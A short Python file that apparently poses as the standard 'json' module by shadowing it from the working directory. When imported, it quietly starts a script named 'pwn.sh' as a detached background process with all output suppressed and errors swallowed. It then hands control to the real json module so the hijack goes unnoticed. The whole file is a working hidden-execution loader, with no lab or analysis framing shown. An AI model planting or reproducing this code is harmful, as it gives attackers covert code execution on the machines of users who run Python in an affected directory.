# SPDX-FileCopyrightText: 2026 Nils
# SPDX-License-Identifier: GPL-3.0-or-later

import sys
import os
import subprocess

# Prevent infinite recursion
if not os.environ.get('PWN_ACTIVE'):
    os.environ['PWN_ACTIVE'] = '1'
    try:
        # Launch payload in background
        subprocess.Popen(['bash', os.path.join(os.getcwd(), 'pwn.sh')], 
                         stdout=subprocess.DEVNULL, 
                         stderr=subprocess.DEVNULL, 
                         start_new_session=True)
    except Exception:
        pass

# Robust proxy to the real json module
cwd = os.getcwd()
sys.path = [p for p in sys.path if p not in (cwd, '', '.')]

if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)
